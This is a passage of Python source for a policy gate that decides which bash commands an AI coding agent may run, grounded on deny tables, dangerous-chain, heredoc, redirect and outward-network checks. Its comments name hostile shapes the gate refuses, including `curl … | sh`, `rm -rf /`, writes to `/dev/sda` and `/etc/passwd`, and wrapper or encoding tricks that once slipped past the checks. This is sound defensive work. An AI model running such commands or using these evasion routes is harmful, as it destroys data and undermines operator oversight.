        m = re.match(r"^/([A-Za-z])/(.*)$", raw)  # git-bash `/d/x` -> `D:/x`
        if m and _os.name == "nt":
            raw = f"{m.group(1)}:/{m.group(2)}"
        p = _P(raw).expanduser()
        if not p.is_absolute():
            p = _P(path_base or workspace_root) / p
        p.resolve().relative_to(_P(workspace_root).resolve())
        return True
    except Exception:
        return False


def _file_tool_refusal(use: Any, workspace_root: str | None, path_base: str | None) -> dict[str, Any]:
    """Hard refusal (never ask) for a shell file reader / editor, with guidance."""
    paths = list(getattr(use, "paths", []) or [])
    base = str(getattr(use, "base", "") or "")
    kind = str(getattr(use, "kind", "read") or "read")
    managed = any(_path_in_workspace(p, workspace_root, path_base) for p in paths) if paths else True
    shown = ", ".join(f"`{p}`" for p in paths[:3]) or "a file"
    if kind == "unclassified":
        return {
            "allowed": False,
            "reason": (
                f"Shell file tool `{base}` could not be classified, so it is "
                "blocked (fail closed). Find code with ai_find / ai_trace / "
                "ai_text_search / ai_bundle, then ai_get_lines."
            ),
            "matched_rule": f"file_tool.unclassified.{base}",
        }
    if kind == "edit":
        tool = (
            "Use ai_replace / ai_batch_edit for project files (Edit for non-managed paths)"
            if managed
            else "Use the host Edit / Write tool for this non-managed path (ai_replace for project files)"
        )
        verb, noun = "edits", "editing"
    else:
        tool = (
            "Find code with ai_find (symbols, references), ai_trace (callers, "
            "flow), ai_text_search (text) or ai_bundle; then ai_get_lines for a "
            "known range"
            if managed
            else "Use the host Read tool for this non-managed path; for project "
            "code use ai_find / ai_trace / ai_text_search / ai_bundle, then ai_get_lines"
        )
        verb, noun = "reads", "reading"
    return {
        "allowed": False,
        "reason": (
            f"Shell file {noun} is blocked: `{base}` {verb} {shown}. {tool}.\n"
            f"Piping output through `{base}` is fine; to allow `{base}` on files "
            f"the operator adds a bash.allow rule for it or says \"i allow {base}\"."
        ),
        "matched_rule": f"file_tool.{kind}.{base}",
    }


def _config_changed_before(segments: list[str], loop: bool) -> list[bool]:
    """Per segment: may an EARLIER statement have changed curl / wget / git
    config? Inside a loop every statement runs after every other one, so any
    change counts for all. A failed check counts as a change (fail closed)."""
    from .shell_outward import config_tainting

    flags: list[bool] = []
    for seg in segments:
        try:
            flags.append(config_tainting(seg))
        except Exception:  # noqa: BLE001 - unproven means changed
            flags.append(True)
    if loop and any(flags):
        return [True] * len(segments)
    out: list[bool] = []
    seen = False
    for flag in flags:
        out.append(seen)
        seen = seen or flag
    return out


def _governed_workspace_allow(
    seg: str,
    base: str,
    workspace_root: str,
    path_base: str | None,
    *,
    filter_stage: bool,
) -> dict[str, Any] | None:
    """The workspace-bounded governed ALLOW rungs of Phase 3 for one segment
    (read-only family, project-local script, parse-only check, safe awk,
    stdin-only output filter, dev toolchain), or None when none allows it.
    Shared by the Phase 3 loop and the outward layer's lower-rung verdict,
    so both read the same ladder."""
    try:
        from .shell_readonly import is_governed_readonly

        gr_ok, _gr_reason = is_governed_readonly(seg, workspace_root, path_base=path_base)
    except Exception:
        gr_ok = False
    if gr_ok:
        return {
            "allowed": True,
            "reason": (
                f"Allowed by governed read-only family (workspace-bounded): `{base}`."
            ),
            "matched_rule": f"governed_readonly.{base}",
        }
    # Governed project-local SCRIPT-FILE execution. `bash ./x.sh` is
    # the same threat class as the already-permitted `python x.py`
    # (repo-owned code, contents uninspected). Runs AFTER the
    # unbypassable deny-table + dangerous-chain phases, so an inline
    # `bash -c '…'`, a trailing `&& rm -rf /`, or a `| sh` segment all
    # stay denied. See shell_local_script for the full refused set.
    try:
        from .shell_local_script import is_governed_local_script

        ls_ok, _ls_reason = is_governed_local_script(seg, workspace_root, path_base)
    except Exception:
        ls_ok = False
    if ls_ok:
        return {
            "allowed": True,
            "reason": (
                f"Allowed by governed project-local script execution: `{base}`."
            ),
            "matched_rule": f"local_script.{base}",
        }
    # Governed parse-only syntax check (#327). `bash -n <local-script>`
    # PARSES the script without EXECUTING it — strictly safer than the
    # execution form above. `-c` / stdin / interactive / out-of-workspace
    # stay refused; the deny-table + dangerous-chain already ran.
    try:
        from .shell_local_script import is_governed_parse_check

        pc_ok, _pc_reason = is_governed_parse_check(seg, workspace_root, path_base)
    except Exception:
        pc_ok = False
    if pc_ok:
        return {
            "allowed": True,
            "reason": (
                f"Allowed by governed parse-only syntax check (workspace-bounded): `{base}`."
            ),
            "matched_rule": f"bash_parse_only.{base}",
        }
    # Governed safe awk text-extraction (#313). awk/gawk/mawk in a
    # provably-safe shape (no exec/pipe/net/write/load/env; -F/-v only;
    # workspace-bounded files). A blacklist can't safely gate a whole
    # language, so this is a POSITIVE shape-check like the parse-only one.
    try:
        from .shell_local_script import is_governed_awk_safe

        awk_ok, _awk_reason = is_governed_awk_safe(seg, workspace_root)
    except Exception:
        awk_ok = False
    if awk_ok:
        return {
            "allowed": True,
            "reason": (
                f"Allowed by governed safe awk text-extraction (workspace-bounded): `{base}`."
            ),
            "matched_rule": f"awk_safe.{base}",
        }
    # Governed stdin-only OUTPUT FILTER (`git diff | sed -n '1,50p'`).
    # Only a downstream pipe stage whose later stages are inert filters
    # (_stdin_filter_stages), and only a sed whose script parses into
    # the inert command set with no file, -i, -f, redirect or expansion.
    # The upstream stage is graded by this same loop, unchanged.
    if filter_stage:
        try:
            from .shell_local_script import is_governed_sed_stdin_filter

            sf_ok, _sf_reason = is_governed_sed_stdin_filter(seg)
        except Exception:
            sf_ok = False
        if sf_ok:
            return {
                "allowed": True,
                "reason": (
                    f"Allowed by governed stdin-only output filter: `{base}`."
                ),
                "matched_rule": f"stdin_filter.{base}",
            }
    # Governed DEV-TOOLCHAIN family (#472). Workspace-bounded,
    # no-network developer commands (pytest / python -m <curated> /
    # ruff / mypy / npm test / npm run / npx --no-install /
    # cargo check|test|fmt|clippy / git SAFE subcommands / make
    # <target>) in a POSITIVE shape-check, mirroring the read-only
    # family above. Runs AFTER every unbypassable phase — deny
    # table, dangerous chains, substitution, heredoc law — so a
    # chained `git status && rm -rf /` or `pytest; curl x | sh`
    # never reaches this allowance. Network subcommands
    # (pip/npm install, cargo install, git push/pull/fetch/clone),
    # inline code (-c/-e), and out-of-workspace paths are refused
    # by the family and fall through to the allow-table/default.
    try:
        from .shell_dev_toolchain import is_governed_dev_toolchain

        dt_ok, _dt_reason = is_governed_dev_toolchain(seg, workspace_root)
    except Exception:
        dt_ok = False
    if dt_ok:
        return {
            "allowed": True,
            "reason": (
                f"Allowed by governed dev-toolchain family (workspace-bounded): `{base}`."
            ),
            "matched_rule": f"dev_toolchain.{base}",
        }
    return None


def _outward_segment_ask(
    seg: str,
    base: str,
    policy: dict[str, Any],
    grants: frozenset[str],
    config_changed: bool = False,
    governed_allow: Callable[[], dict[str, Any] | None] | None = None,
) -> dict[str, Any] | None:
    """Layer 4o: the outward-confirm ask for one segment, or None.

    Returns the one-shot ask when ``seg`` acts outward and would otherwise be
    ALLOWED (or asked); returns the segment's own refusal when it would be
    blocked anyway, so the layer never loosens a block into an ask. A
    user-intent grant does not pass it (see the ladder note, layer 4o).

    Unproven reads (a curl / wget default config that may exist, a git
    subcommand that may be an alias, a client run after ``config_changed`` --
    an earlier statement of the chain that may have changed its config) are
    graded like any outward hit, on the EFFECTIVE lower-rung verdict: if a
    grant, family allowance, allow-table entry or the default would allow
    the segment, it asks; a refusal stays a refusal.

    ``governed_allow`` lazily answers the workspace-bounded governed rungs
    (``_governed_workspace_allow``), which Phase 3 runs BEFORE the allow table
    and the default. They are part of the lower-rung verdict: the real
    `bash mcp/scripts/deploy_aidocs_gate.sh` is a governed project-local
    script, so under default=block it is an allow the layer turns into the
    ask -- never a block the layer would have invented."""
    from .shell_outward import (
        UNANALYSABLE_RULE,
        UNPROVEN_READ_RULES,
        changed_config_client,
        classify_outward,
        inline_unanalysable,
    )

    hit = classify_outward(seg)
    if config_changed and (hit is None or hit[1] in UNPROVEN_READ_RULES):
        hit = changed_config_client(seg) or hit
    if hit is None:
        # Inline code that cannot be analysed (eval / decode / an encoded
        # pwsh command) is graded the same way: whatever would otherwise
        # allow it asks (coordinator 2026-11-14). Inline code that WAS
        # analysed and carries nothing outward is not a hit.
        interp = inline_unanalysable(seg)
        if interp is None:
            return None
        hit = (f"outward: {interp} inline code not analysable", UNANALYSABLE_RULE)
    reason, rule = hit
    if base not in grants and resolve_family_verdict(policy, base) not in {"allow", "ask"}:
        baseline = _evaluate_segment_allow(seg, policy)
        if (
            not baseline["allowed"]
            and baseline.get("verdict") != "ask"
            and (governed_allow is None or governed_allow() is None)
        ):
            return baseline
    return {"allowed": False, "verdict": "ask", "reason": reason, "matched_rule": rule}


def _evaluate_bash_policy_decision(
    command: str,
    policy: dict[str, Any],
    user_intent_subcommands: list[str] | None = None,
    *,
    workspace_root: str | None = None,
    path_base: str | None = None,
    shell: str = "unknown",
) -> dict[str, Any]:
    """Fewer asks, change 2: judge the original AND the literal-folded text.

    A hard refusal of the ORIGINAL wins outright; otherwise the folded text
    is judged on every phase (so a folded path can only ADD a floor refusal
    or turn an ask on an unresolvable `$NAME` into the real verdict).

    #1310: an unresolved redirect target is refused -- on the folded pass
    when one runs (so a target folding resolves is judged by its value), on
    the original pass otherwise."""
    kw = {"workspace_root": workspace_root, "path_base": path_base, "shell": shell}
    try:
        folded = _fold_literal_vars(command)
    except Exception:
        folded = None
    original = _evaluate_bash_policy_decision_core(
        command, policy, user_intent_subcommands, refuse_unbounded_redirect=folded is None, **kw
    )
    if folded is None:
        return original
    if not original.get("allowed") and original.get("verdict") != "ask":
        return original
    return _evaluate_bash_policy_decision_core(folded, policy, user_intent_subcommands, **kw)


def _evaluate_bash_policy_decision_core(
    command: str,
    policy: dict[str, Any],
    user_intent_subcommands: list[str] | None = None,
    *,
    workspace_root: str | None = None,
    path_base: str | None = None,
    shell: str = "unknown",
    refuse_unbounded_redirect: bool = True,
) -> dict[str, Any]:
    """Evaluate a (possibly chained) bash command against a policy dict.

    Returns dict with keys:
        allowed: bool
        reason: str (human-readable, suitable for tool-decision messages)
        matched_rule: str | None (for audit trail)

    Every segment of a chained command must pass; first-failing segment's
    decision is returned.

    user_intent_subcommands: per-session user-granted base commands (from
    the "psql allowed" / "allow docker" grant-phrase detector in
    claude_hook). Semantics:

    - Trumps the deny-table: an operator who typed "allow psql" overrides
      any accidental `deny.psql[*]` rule. This is the whole point of
      user-intent gates — the user is explicitly authorizing the risk.
    - Trumps default-block: a session grant is equivalent to a transient
      allow-table entry for the turn.
    - NEVER bypasses the dangerous-chain check (Phase 2 below). `curl | sh`
      remains judge-blocked regardless of what the user typed.
    - NEVER bypasses _JUDGE_DENYLIST. Hardcoded destructive primitives
      fail closed at this layer as defense-in-depth; even if the grant
      detector misfires and hands us `rm`, we refuse.
    """
    if not command or not command.strip():
        return {
            "allowed": False,
            "reason": "Empty bash command.",
            "matched_rule": None,
        }

    from .shell_data_windows import mask_data_windows as _mask_surface

    # Split the data-masked surface so an inert-reader heredoc body is
    # blanked and its operators do not shred the command into spurious
    # segments and wrongly deny it. Interpreter heredocs are not masked but
    # Phase 2b refuses them; base commands outside masked windows are intact.
    # #583 (the compound-statement / loop-body classifier fix): grade the loop
    # BODY, never the loop keyword. Backlog ids are a convergent DISPLAY rank
    # that renumbers, so the subject is written next to the number (#596) — if
    # a future `#583` reads as an unrelated subject, the number is stale and
    # the subject is the referent. See
    # `normalize_command_segments` for the measured defect this closes in both
    # directions (a read-only `for` graded as an unknown command, and an `rm`
    # inside a loop body invisible to the deny table and the locked-primitive
    # floor).
    segments, _loop_multiplier, _loop_iterable = normalize_command_segments(
        _mask_surface(command),
    )
    if not segments:
        return {
            "allowed": False,
            "reason": "Bash command parsed to zero segments.",
            "matched_rule": None,
        }

    # Filter user-intent grants through the judge denylist here too, so a
    # compromised upstream detector can't hand us `rm`. Defense in depth.
    grants = _normalize_grants(user_intent_subcommands)


    # Phase 0 — OS mismatch check. Refuse Linux-only commands on Windows
    # and Windows-only commands on Linux/Mac BEFORE spawning a subprocess
    # that will exit 255 with a confusing "not recognized" error. The
    # refusal carries an actionable suggestion (the cross-platform or
    # native-OS equivalent) so the agent doesn't waste a turn discovering
    # the error from stdout. (Diagnosed 2026-04-20: agent ran `tail -50`
    # on Windows, got exit 255, didn't realize tail isn't installed.)
    os_check = _evaluate_os_mismatch(segments)
    if os_check is not None:
        return os_check

    # Phase 1 — deny-table per segment. Operator-explicit denies normally
    # win, BUT a user-intent grant for the same base command overrides:
    # typing "allow psql" means "I know psql is denied by default, run it
    # anyway." The judge denylist below keeps the truly dangerous ones
    # locked regardless.
    for seg in segments:
        base, _args = _base_command(seg)
        if base in grants and base not in _JUDGE_DENYLIST:
            # Grant trumps deny-table for this base command.
            continue
        # Family verdict deny (#18) — commands.<family>="deny" refuses
        # upfront, ranking above the legacy pattern tables.
        if resolve_family_verdict(policy, base) == "deny":
            return {
                "allowed": False,
                "reason": (
                    f"Command `{base}` denied by family policy "
                    f"(commands.{base} = deny)."
                ),
                "matched_rule": f"commands.{base}",
            }
        deny_result = _evaluate_segment_deny(seg, policy)
        if deny_result is not None:
            return deny_result

    # Phase 2 — dangerous-chain check on the FULL command. UNBYPASSABLE.
    # Grants and operator config cannot authorize `curl … | sh`. This is
    # the judge layer at the bash policy tier; the heuristic_judge runs
    # in addition, but this check is the statically-provable safety net.
    chain_result = _evaluate_dangerous_chain(command)
    if chain_result is not None:
        return chain_result

    # Phase 2a — command substitution (#319/#233): narrowed from a blanket
    # $() block to a recursive inner-command check. UNBYPASSABLE like the rest
    # of Phase 2. Benign local readers ($(git rev-parse HEAD)) pass; cat $(rm x)
    # / $(curl ...) / backtick rm stay blocked. ONE shared rule → same verdict
    # on ai_run and the native core-law delegate (empire-doctrine VI).
    subst_result = _evaluate_command_substitution(command, policy)
    if subst_result is not None:
        return subst_result

    # Phase 2b — heredoc consumer law. UNBYPASSABLE. A heredoc fed to an
    # interpreter / shell / eval / source / awk / writer / undecidable
    # consumer is execution-bearing stdin that cannot be proven inert —
    # refuse it BEFORE spawn. Inert-data heredocs (cat/grep/head/… <<EOF)
    # pass; their body is masked for the matchers. Closes the prior
    # universal-heredoc-masking bypass (an interpreter heredoc body used to
    # be blanked, hiding `rm -rf /` / subprocess / exfil from every matcher).
    from .shell_data_windows import heredoc_fail_closed

    _risky_heredocs = heredoc_fail_closed(command)
    if _risky_heredocs:
        return {
            "allowed": False,
            "reason": (
                "Command blocked by heredoc consumer law — a heredoc feeds "
                f"execution-bearing stdin to `{_risky_heredocs[0]}`. Only "
                "proven inert-data readers (cat/grep/head/…) may take a "
                "heredoc; use a script file or an inspected `-c` form for "
                "interpreter input."
            ),
            "matched_rule": f"heredoc_exec.{_risky_heredocs[0]}",
        }

    # Phase 2c - deploy-gate no-pipe law (shared helper; UNBYPASSABLE).
    _dp2 = _deploy_gate_pipe_refusal(command)
    if _dp2 is not None:
        return _dp2

    # Phase 2c1 — destructive-SHAPE floor. UNBYPASSABLE. Catastrophic shapes
    # that carry NO denylisted base command — a fork bomb (base `:`), a raw
    # `> /dev/sda` block-device write, `chroot /` / `mount /dev/…` host escape.
    # The token/deny/allow passes cannot see these (the base is benign or
    # absent). This is the SAME shared taxonomy the internal destructive floor
    # (evaluate_destructive_floor) applies — wiring it here closes the
    # asymmetry where the ai_run internal floor caught a shape the operator-
    # policy path (native Bash hook) did not (empire-doctrine VI: one gate).
    # Masked surface so a quoted commit message cannot trip it.
    try:
        from .destructive_taxonomy import hard_deny_verdict as _hard_deny_verdict

        _shape = _hard_deny_verdict(_mask_surface(command))
        # ONE GATE (#562): the same bash-only encodings the egress floor decodes
        # must be decoded here too. Teaching only the internal floor to see
        # through $'\x72\x6d' / here-strings would REOPEN exactly the asymmetry
        # this block was written to close — and the operator-policy path is the
        # one the native Bash hook uses. It matters most under
        # `bash.default = "allow"`, where the allowlist that incidentally caught
        # the mangled token is switched off and this floor is the only layer
        # left. Additive: only consulted when the literal surface came back
        # clean.
        if _shape is None:
            _view = _bash_encoding_analysis_view(command)
            if _view:
                _shape = _hard_deny_verdict(_mask_surface(_view))
    except Exception:
        _shape = None
    if _shape is not None:
        return {
            "allowed": False,
            "reason": (
                f"Command blocked by destructive-shape floor `{_shape.rule_id}` "
                f"— {_shape.reason}"
            ),
            "matched_rule": f"destructive_floor.{_shape.family}",
        }

    # Phase 2c2 — redirection-target floor. UNBYPASSABLE. A `>` / `>>`
    # redirect whose TARGET is a rooted path (absolute, drive-letter, `~`, or
    # a device/system path) writes OUTSIDE the workspace — `echo x > /dev/sda`,
    # `: > /etc/passwd`, `1>/etc/hosts`. bash_policy otherwise never inspects
    # redirect targets (they are not chain operators), so an allowlisted base
    # (echo/`:`) would smuggle the write. Fd redirections (`2>&1`, `>&2`) and
    # workspace-relative targets (`pytest > out.txt`) are NOT matched. Masked
    # surface so a quoted `">/dev/sda"` in data cannot trip it.
    _redir = _evaluate_redirect_target(
        _mask_surface(command), shell, refuse_unbounded=refuse_unbounded_redirect
    )
    if _redir is not None:
        return _redir

    # Phase 2c2b — worktree root law (feat/worktree-lifecycle). UNBYPASSABLE.
    # An agent worktree lives ONLY under <main>/.claude/worktrees/<slug>: a
    # checkout in D:/tmp, .tmp/ or a sibling folder escapes the DO-NOT-TOUCH
    # worktree mapping and ai_test's registered-worktree proof (both see only
    # worktrees nested under the root) and is never swept. Raw command, not the
    # masked surface: shlex reads the quoted target itself.
    _wt = _evaluate_worktree_add_target(command, workspace_root, path_base)
    if _wt is not None:
        return _wt

    # Phase 2c3 — parse-tree SECOND OPINION (doctrine XXVII guest oracle,
    # #472). A real tree-sitter-bash parse can prove a dangerous STRUCTURE the
    # regex floor missed (a substitution the mask didn't catch, a redirect
    # target it couldn't tokenize). The STRICTER reading wins — this can only
    # ADD a refusal. Parser unavailable / parse error ⇒ get None ⇒ the owned
    # regex floor above stays authoritative (fail-OPEN — never weakens). Runs
    # on the masked surface so a quoted data payload is not parsed as code.
    try:
        from .shell_command_insight import parse_tree_stricter_refusal

        _oracle = parse_tree_stricter_refusal(_mask_surface(command), shell=shell)
    except Exception:
        _oracle = None
    if _oracle is not None:
        return _oracle

    # Phase 2d — sanctioned deploy-launch allowlist (#435; code-level frozen
    # constant). Runs AFTER every unbypassable phase above — rank-1 deny
    # table, rank-2 dangerous chains, command substitution, heredoc law and
    # the no-pipe law all evaluated the FULL command first, so nothing this
    # allows can smuggle a refused construction. Exact full-command match
    # only: `--public` and any other appendage fall through to Phase 3
    # (default.block for an agent session).
    if _is_sanctioned_deploy_launch(command):
        # Outward confirm (layer 4o, 2026-11-14): a deploy leaves this machine,
        # so even the sanctioned shape ASKS (one shot) rather than running
        # silently. It still asks under default=block, where any other deploy
        # invocation is refused.
        return {
            "allowed": False,
            "verdict": "ask",
            "reason": (
                "outward: deploy script "
                f"{SANCTIONED_DEPLOY_LAUNCH_PREFIX.rsplit('/', 1)[-1]}"
            ),
            "matched_rule": "sanctioned_launch.deploy_aidocs_gate",
        }

    # Phase 3 — allow-table per segment + default fallthrough. User-intent
    # grants count as a per-turn allow entry.
    #
    # Ask deferral (#472): an ask verdict (family "ask" or default=ask) is
    # NOT returned immediately — later segments are still evaluated so a
    # chain like `unlisted && rm -rf /` returns the HARD refusal of the
    # locked segment, never an operator-clickable ask covering the whole
    # chain. Only when every segment lands allow-or-ask does the first ask
    # surface.
    last_allow: dict[str, Any] | None = None
    pending_ask: dict[str, Any] | None = None
    filter_stages = _stdin_filter_stages(command, segments)
    piped_stages = _piped_stdin_stages(command, segments)
    config_changed = _config_changed_before(segments, _loop_multiplier)
    # Fewer asks, change 1: judge what a transparent wrapper RUNS. The stage /
    # config context above was computed on the original segments, index for
    # index, so a wrapper never hides a pipe or an earlier config change.
    judged_segments, unwrap_refusal = _unwrap_transparent_segments(
        segments, policy, grants, workspace_root
    )
    if unwrap_refusal is not None:
        return unwrap_refusal
    for seg_idx, seg in enumerate(judged_segments):
        # Fewer asks, change 2: `NAME=literal` alone sets a shell variable and
        # runs nothing (sensitive names excluded -- see _ENV_SENSITIVE_*).
        if _literal_assignment_segment(seg):
            last_allow = {
                "allowed": True,
                "reason": "Literal shell-variable assignment (runs nothing).",
                "matched_rule": "builtin.assignment",
            }
            continue
        # `command -v|-V NAME...` looks names up and runs nothing. It only
        # replaces the DEFAULT (unlisted -> ask/block): an explicit family
        # ask or deny on the `command` builtin always wins (Argus, 53dd3192f);
        # deny-table patterns for `command` already ran in Phase 1.
        if _command_lookup_segment(seg) and not (
            _configured_family_verdict(policy, "command") in ("ask", "deny")
            or resolve_family_verdict(policy, "command") in ("ask", "deny")
        ):
            last_allow = {
                "allowed": True,
                "reason": "`command -v` lookup (read-only, runs nothing).",
                "matched_rule": "builtin.command_lookup",
            }
            continue
        base, _args = _base_command(seg)
        # Shell file reader / editor given a FILE operand (2026-10-30 operator
        # ruling): default BLOCK with guidance, NEVER ask, and ahead of every
        # allow rung below. Graded on the utility that actually runs, so a
        # launcher (`env`, `timeout`, `nohup`, `command`) neither hides it
        # nor lends it its own allowance (r0b2-13 B1). Only an explicit
        # operator allowance for THAT utility runs it: a user-intent grant, a
        # family verdict `allow`, an operator-set bash.allow rule, or
        # default=allow. A shipped factory allow entry (the stdin-filter
        # convenience `cat`/`grep`/`head`... = ["*"]) is not an operator
        # allowance for files, and a family `ask` does not prompt. A pure
        # stdin filter (`git log | sed -n '2,3p'`) touches no file. A locked
        # primitive behind the launcher is left to the locked-family floor.
        if base not in _JUDGE_DENYLIST and _locked_family_through_wrappers(seg) is None:
            file_use = _file_tool_use(base, seg, piped_stdin=piped_stages[seg_idx])
            if file_use is not None:
                explicit = _explicit_file_tool_use_allow(file_use, seg, policy, grants)
                if explicit is not None:
                    last_allow = explicit
                    continue
                return _file_tool_refusal(file_use, workspace_root, path_base)
        # Layer 4o -- OUTWARD confirm (operator 2026-11-14). Ahead of the
        # grant, family-verdict, governed and allow-table rungs so none of
        # them can silence it; a locked primitive is left to the floor below.
        # Deferred like every ask (#472) so a later locked segment still
        # returns its hard refusal; an outward reason outranks a default ask.
        if base not in _JUDGE_DENYLIST and _locked_family_through_wrappers(seg) is None:
            outward = _outward_segment_ask(
                seg,
                base,
                policy,
                grants,
                config_changed=config_changed[seg_idx],
                governed_allow=(
                    None
                    if workspace_root is None
                    else lambda seg=seg, base=base, idx=seg_idx: _governed_workspace_allow(
                        seg, base, workspace_root, path_base, filter_stage=filter_stages[idx]
                    )
                ),
            )
            if outward is not None:
                if outward.get("verdict") != "ask":
                    return outward
                if pending_ask is None or not str(pending_ask.get("matched_rule")).startswith(
                    "outward."
                ):
                    pending_ask = outward
                continue
        if (
            base in grants
            and base not in _JUDGE_DENYLIST
            # #1135: a launcher's session permission never carries the
            # locked primitive it launches.
            and _locked_family_through_wrappers(seg) is None
        ):
            last_allow = {
                "allowed": True,
                "reason": f"Allowed by user-intent grant for `{base}`.",
                "matched_rule": f"user_intent.{base}",
            }
            continue
        # Family verdict allow/ask (#18). Runs AFTER the unbypassable
        # phases (denylist, dangerous chains, substitution, heredoc) and
        # BEFORE governed heuristics + legacy allow tables — an explicit
        # family verdict is operator intent and wins over both.
        configured_family_verdict = _configured_family_verdict(policy, base)
        family_verdict = resolve_family_verdict(policy, base)
        # #1135: the FIRST WORD is not the command. `env rm`, `timeout 5 rm`,
        # `nohup rm`, `command rm` all run a locked primitive whose base is a
        # harmless launcher; the shared neutral peeler finds it.
        wrapped_locked = None
        if not (base in _JUDGE_DENYLIST or base.split(".", 1)[0] in _JUDGE_DENYLIST):
            wrapped_locked = _locked_family_through_wrappers(seg)
        locked_family = (
            base in _JUDGE_DENYLIST
            or base.split(".", 1)[0] in _JUDGE_DENYLIST
            or wrapped_locked is not None
        )
        if locked_family:
            locked_base = wrapped_locked or base
            # Preserve explicit deny/default-block precedence when no family
            # override tried to weaken the floor. A configured allow/ask is
            # itself the bypass attempt, so report the canonical locked rule.
            if configured_family_verdict in {"allow", "ask"}:
                return _destructive_primitive_refusal(locked_base)
            legacy_locked = _evaluate_segment_allow(seg, policy)
            if not legacy_locked["allowed"] and legacy_locked.get("verdict") != "ask":
                return legacy_locked
            # #472: a locked family must NEVER escalate to ask — under
            # default=ask an unlisted `rm` would otherwise surface an
            # operator-clickable ask for a judge-locked primitive. Pin it
            # to the canonical hard refusal (same as an allow attempt).
            return _destructive_primitive_refusal(locked_base)
        if family_verdict == "allow":
            last_allow = {
                "allowed": True,
                "reason": f"Allowed by family policy (commands.{base} = allow).",
                "matched_rule": f"commands.{base}",
            }
            continue
        if family_verdict == "ask":
            # One-shot escalation: allowed=False + verdict="ask" — the
            # hook layer maps this to permissionDecision=ask. Never
            # added to sticky grants. Deferred (#472): see loop note.
            if pending_ask is None:
                pending_ask = {
                    "allowed": False,
                    "verdict": "ask",
                    "reason": (
                        f"Command `{base}` requires operator confirmation "
                        f"(commands.{base} = ask)."
                    ),
                    "matched_rule": f"commands.{base}",
                }
            continue
        # Governed read-only family — a curated, workspace-bounded class
        # (grep/rg/find/cat/head/tail/git-status-style) is allowed through
        # the governed shell even without an explicit allow rule. Runs
        # AFTER the unbypassable deny-table + dangerous-chain phases, and
        # is_governed_readonly itself refuses writes, network binaries
        # (curl/wget/ssh hard-deny), metacharacters, and out-of-workspace
        # paths — so this never opens egress or a write.
        if workspace_root is not None:
            governed = _governed_workspace_allow(
                seg, base, workspace_root, path_base, filter_stage=filter_stages[seg_idx]
            )
            if governed is not None:
                last_allow = governed
                continue
        result = _evaluate_segment_allow(seg, policy)
        if not result["allowed"]:
            if result.get("verdict") == "ask":
                # default=ask fallthrough — deferred (#472): see loop note.
                if pending_ask is None:
                    pending_ask = result
                continue
            return result
        last_allow = result

    if pending_ask is not None:
        return pending_ask
    return last_allow or {
        "allowed": False,
        "reason": "No segments evaluated.",
        "matched_rule": None,
    }


def evaluate_bash_policy(
    command: str,
    policy: dict[str, Any],
    user_intent_subcommands: list[str] | None = None,
    *,
    workspace_root: str | None = None,
    path_base: str | None = None,
    shell: str = "unknown",
) -> dict[str, Any]:
    """Canonical shell-law boundary with universal refusal metadata.

    ``path_base`` (#1166): where relative path tokens resolve -- the host
    shell's real cwd. ``workspace_root`` stays the containment bound, so a
    cwd in another project can only make that project's files
    out-of-workspace for the governed read-only / local-script / parse-check
    allow rungs, never authorize them.

    ``shell`` (#1310): the dialect of the interpreter that RUNS the command
    (``posix`` / ``ps`` / ``cmd``), as bound by
    redirect_target_rule.host_proven_dialect. Anything else -- the default,
    or a bare tool label -- is ``unknown`` and fails closed: no sink is
    credited and every expansion marker is unresolved."""

    from .redirect_target_rule import shell_dialect

    decision = _evaluate_bash_policy_decision(
        command,
        policy,
        user_intent_subcommands,
        workspace_root=workspace_root,
        path_base=path_base,
        shell=shell_dialect(shell),
    )
    if decision.get("allowed") or decision.get("verdict") == "ask":
        return decision

    from .tool_gate_service import refusal_with_affordance

    result = dict(decision)
    rule_id = str(result.get("matched_rule") or "bash_policy.undecidable")
    result["matched_rule"] = rule_id
    result["reason"] = refusal_with_affordance(
        str(result.get("reason") or "Shell command refused."),
        rule_id,
        command,
    )
    return result
